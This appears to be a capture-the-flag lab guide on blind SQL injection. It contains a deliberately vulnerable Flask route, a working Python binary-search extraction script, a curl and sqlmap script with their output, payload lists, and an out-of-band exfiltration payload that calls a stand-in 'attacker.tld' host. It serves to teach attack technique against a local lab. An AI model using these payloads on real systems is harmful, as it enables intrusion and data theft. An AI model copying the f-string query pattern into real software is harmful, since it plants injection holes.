# Blind SQL Injection (Boolean and Time-Based)

> **Category:** Web · Injection · **Difficulty:** Intermediate · **Lab demo:** `solves/s09_blind.py` (verified ✔)
> **Related:** [08 SQL injection](../../challenge-types/sql-injection/README.md) · toolkit `web/blind_extractor.py`
> **Practice first:** exercise W09 in [EXERCISES.md](../../scripts/lab/EXERCISES.md) (local lab). The worked example below is its solution.

## Overview
- **What:** SQL injection where the response never shows query results or errors, only a **difference**: a different message (boolean-based) or a different response time (time-based). You extract data by asking yes/no questions.
- **Objective:** Rebuild a secret (password, flag) one character at a time.
- **Concepts:** Oracles, `SUBSTR`/`ASCII`, binary search, timing noise, automation.
- **Why organisers use it:** It tests whether you can turn a one-bit side channel into full data extraction, efficiently and with a script.
- **Difficulty:** Intermediate. Time-based on a noisy network is Advanced.

## Recognition
- **Descriptions:** "Check if a username is taken", "We only tell you if it exists", "No errors, no output", "Is it true?", "Patience is a virtue".
- **Signals:**
  - A feature returning only yes/no: username availability, "item in stock", "valid coupon", "user exists".
  - `admin' AND 1=1-- -` and `admin' AND 1=2-- -` give **different** responses while `'` alone gives no error.
  - Time-based: no visible difference at all, but `' AND SLEEP(3)-- -` takes three seconds longer.
- **Different from [08](../../challenge-types/sql-injection/README.md):** nothing from the database is ever printed, so UNION is useless.

## Prerequisites
- **Essential**
  - **Oracle:** any observable that tells you whether your injected condition was TRUE.
  - Extracting a character: `SUBSTR(secret, i, 1)` → its code: `UNICODE()` (SQLite), `ASCII()` (MySQL/Postgres/MSSQL).
  - **Binary search:** "is code > 79?" halves the range each time: ~7 requests per character instead of ~95.
- **Helpful**
  - Length first: `LENGTH(secret) > n`.
  - Time functions: MySQL `SLEEP(n)`, Postgres `pg_sleep(n)`, MSSQL `WAITFOR DELAY '0:0:3'`, SQLite has none (use heavy `randomblob()`/`LIKE` work).
- **Advanced**
  - Conditional errors as an oracle (`CASE WHEN cond THEN 1/0 ELSE 1 END`), out-of-band DNS, multithreaded extraction, handling unstable timing with repeated measurements.

## Tools
| Tool | Use | Command | Mistake |
|---|---|---|---|
| Burp Repeater | Confirm TRUE vs FALSE manually | compare `AND 1=1` / `AND 1=2` | Not finding a *stable* differentiator |
| `web/blind_extractor.py` | Generic binary-search extractor (boolean or time) | see G | Uncalibrated oracle (it refuses if 1=1/1=2 don't differ) |
| sqlmap | `--technique=B` or `T` | `sqlmap -u URL --technique=B --string='"available":false'` | Too slow without `--string`; very noisy |
| Python requests | Custom logic | solve script below | Not using a Session (slower) |

### Scripts and automation
**`challenges/web/scripts/blind_extractor.py`**
- **Purpose:** extract any SQL expression through a boolean or timing oracle with binary search (for both the length and every character). It refuses to run if the oracle isn't calibrated (1=1 must be TRUE and 1=2 FALSE).
- **Dependencies:** `requests`.
- **Options:** `--dialect sqlite|mysql|postgres|mssql` (switches `unicode/ascii/substr` syntax) · `--true-if-contains STR` · `--false-if-contains STR` · `--true-status CODE` · `--time SECONDS` · `-X POST -d 'u=...{COND}...'` · `--max-len`.
- **Output:** progress on stderr; the extracted value on stdout (pipe-friendly).
- **Limitations:** single-threaded; printable ASCII (32–126) assumed; time mode needs a stable network.

## Solving workflow
1. **Find the input and both responses.** Note exactly what changes between "exists" and "doesn't exist" (a word, a JSON value, a status, a length).
2. **Confirm injection with a tautology pair.** `known' AND 1=1-- -` vs `known' AND 1=2-- -`. *Expect:* they behave like "exists" and "doesn't exist". Use a value you know exists (e.g. `admin`).
3. **Build the oracle function** `truth(cond) -> bool` in Python. **Calibrate:** `truth("1=1") == True` and `truth("1=2") == False`.
4. **Fingerprint the DBMS** with functions that only exist in one: `truth("sqlite_version() IS NOT NULL")`, `truth("@@version IS NOT NULL")`.
5. **Confirm the target exists:** `(SELECT count(*) FROM vault) > 0`. Guess common names (`flag`, `flags`, `secret`, `users`), or extract `sqlite_master`/`information_schema` names blindly.
6. **Get the length** with `LENGTH(x) = n` (or binary search).
7. **Binary-search each character** with `UNICODE(SUBSTR(x,i,1)) > mid`.
8. **If no boolean difference exists:** switch to time-based (`IF(cond,SLEEP(2),0)`), measure the baseline 3–5 times, and use a threshold well above the noise.

## Worked example (verified in the local lab)
**Challenge (fictional):** *"Pick a username! We'll tell you if it's available. Nothing else."* Target: `http://localhost:5000/blind/check?username=`.

**Vulnerable code:**
<!-- BEGIN lab-source routes/injection.py:blind_check -->
_Vulnerable code: `challenges/web/scripts/lab/routes/injection.py`_

```python
@bp.get("/blind/check")
def blind_check():
    u = request.args.get("username", "")
    try:
        row = db().execute(f"SELECT 1 FROM users WHERE username = '{u}'").fetchone()
    except sqlite3.Error:
        row = None                                         # errors hidden: truly blind
    return {"available": row is None}
```
<!-- END lab-source routes/injection.py:blind_check -->

**Solve script:**
<!-- BEGIN demo-code s09 -->
_File: `challenges/web/scripts/lab/solves/s09_blind.py`_

```python
"""09 Blind SQL injection (boolean): extract data one character at a time
using binary search on unicode() values."""
import requests
from common import BASE, step, show, done

URL = f"{BASE}/blind/check"


def truth(cond: str) -> bool:
    """True when `cond` is true in SQL. 'available: false' means a row was found."""
    payload = f"admin' AND ({cond})-- -"
    return requests.get(URL, params={"username": payload}).json()["available"] is False


step("Calibrate the oracle")
show("1=1", truth("1=1"))
show("1=2", truth("1=2"))

step("Confirm the table we guess exists, then find the value's length")
show("vault exists", truth("(SELECT count(*) FROM vault)>0"))
length = next(n for n in range(1, 100) if truth(f"(SELECT length(secret) FROM vault)={n}"))
show("length", length)

step("Binary-search each character (about 7 requests per char instead of ~95)")
out, requests_made = "", 0
for i in range(1, length + 1):
    lo, hi = 32, 126
    while lo < hi:
        mid = (lo + hi) // 2
        requests_made += 1
        if truth(f"unicode(substr((SELECT secret FROM vault),{i},1))>{mid}"):
            lo = mid + 1
        else:
            hi = mid
    out += chr(lo)
show("extracted", out)
show("requests", requests_made)
done(out if out.startswith("FLAG{") else None)
```
<!-- END demo-code s09 -->

**Actual output:**
<!-- BEGIN demo-output s09 -->
```text
$ python3 solves/s09_blind.py
[*] Calibrate the oracle
    1=1: True
    1=2: False
[*] Confirm the table we guess exists, then find the value's length
    vault exists: True
    length: 23
[*] Binary-search each character (about 7 requests per char instead of ~95)
    extracted: FLAG{one_bit_at_a_time}
    requests: 155
[+] FLAG: FLAG{one_bit_at_a_time}
```
<!-- END demo-output s09 -->

**Interpretation:** The oracle is `"available": false` (a row matched). `admin' AND (1=1)-- -` → TRUE and `(1=2)` → FALSE: calibrated. The guessed `vault` table exists, the secret's length is 23, and binary search recovered all 23 characters in **155 requests** (≈6.7 per character). A linear scan would have needed about 1,100.

**Why it works:** The query's *result* (row or no row) leaks through the API's availability flag. Every injected condition is ANDed with "username is admin", so the response reveals the condition's truth value.

**Same extraction with the toolkit** (tested):
```bash
python3 blind_extractor.py "http://localhost:5000/blind/check?username=admin' AND ({COND})-- -" \
  --expr "(SELECT secret FROM vault)" --true-if-contains '"available":false'
```

### Kali terminal solution

The same lab challenge solved from a Kali Linux terminal with standard tools (verified: the script below is run by `run_all.py` and must print the flag, see `RESULTS.md`).

<!-- BEGIN demo-kali s09 -->
_File: `challenges/web/scripts/lab/solves/s09_blind.sh` (run from `solves/`)_

```bash
#!/usr/bin/env bash
# 09 Boolean-blind SQL injection from a Kali terminal: see the TRUE/FALSE difference with curl, then sqlmap -technique=B.
set -eu            # (no pipefail: `cmd | head` would abort on SIGPIPE)
U=http://localhost:5000/blind/check
curl -s -G $U --data-urlencode "username=admin' AND 1=1-- -"; echo "   <- TRUE"
curl -s -G $U --data-urlencode "username=admin' AND 1=2-- -"; echo "   <- FALSE"
sqlmap -u "$U?username=admin" -p username --batch --dbms=sqlite --technique=B --dump -T vault --flush-session \
  --output-dir /tmp/wk/sqlmap --disable-coloring 2>&1 | grep -E 'Type:|Payload:|retrieved: FLAG' | tee /tmp/wk/w09
echo "[+] FLAG: $(grep -ao 'FLAG{[^}]*}' /tmp/wk/w09 | head -1)"
```
<!-- END demo-kali s09 -->

Output of the verified run:

<!-- BEGIN demo-kali-output s09 -->
```text
$ bash solves/s09_blind.sh
{"available":false}
   <- TRUE
{"available":true}
   <- FALSE
    Type: boolean-based blind
    Payload: username=admin' AND 9306=9306 AND 'qxFN'='qxFN
[13:10:18] [INFO] retrieved: FLAG{one_bit_at_a_time}
[+] FLAG: FLAG{one_bit_at_a_time}
```
<!-- END demo-kali-output s09 -->

## Troubleshooting and advanced approaches

### Common mistakes and dead ends
- **Using a non-existent base value:** `nobody' AND 1=1` is FALSE regardless. Anchor on a row that exists, or use `' OR (cond)-- -`.
- **Unstable oracle:** response length varies (timestamps, CSRF tokens). Match on a specific string instead.
- **Off-by-one in SUBSTR:** SQL strings are 1-indexed.
- **Time-based false positives:** network jitter. Measure the baseline and require delay ≥ 2× the max baseline.
- **Case and collation:** MySQL `=` can be case-insensitive. Compare `ASCII()` values, not characters.
- **Dead end:** tautology pair shows no difference and no delay. Try other parameters, or the bug isn't SQL (try NoSQL operators or SSTI probes).

### Advanced techniques and variations
- **Bit-by-bit extraction:** `(code >> k) & 1`, 7 fixed requests per character that can run **in parallel** (much faster than binary search with threads).
- **Conditional errors:** `CASE WHEN (cond) THEN 1/0 ELSE 1 END` when only errors (500 vs 200) are visible.
- **Out-of-band:** MySQL on Windows `LOAD_FILE(CONCAT('\\\\',secret,'.attacker.tld\\x'))`; MSSQL `xp_dirtree`; Postgres `COPY ... TO PROGRAM` (if superuser).
- **Blind NoSQL:** `{"password":{"$regex":"^FLAG\\{a"}}`, character by character.

## Quick reference
| | |
|---|---|
| **Recognise** | yes/no feature; `AND 1=1` vs `AND 1=2` differ; no errors shown |
| **First 3 actions** | find a stable TRUE marker · tautology pair on an existing value · calibrate `truth()` in Python |
| **Tools** | blind_extractor.py, Burp Repeater, sqlmap `--technique=B --string=` |
| **Key payloads** | `admin' AND (unicode(substr((SELECT secret FROM vault),1,1))>64)-- -` · MySQL time: `' AND IF((cond),SLEEP(2),0)-- -` |
| **Next steps** | extract table names → columns → value; use creds/flag |
| **Pitfalls** | non-existent anchor, 1-indexing, noisy markers, timing jitter |
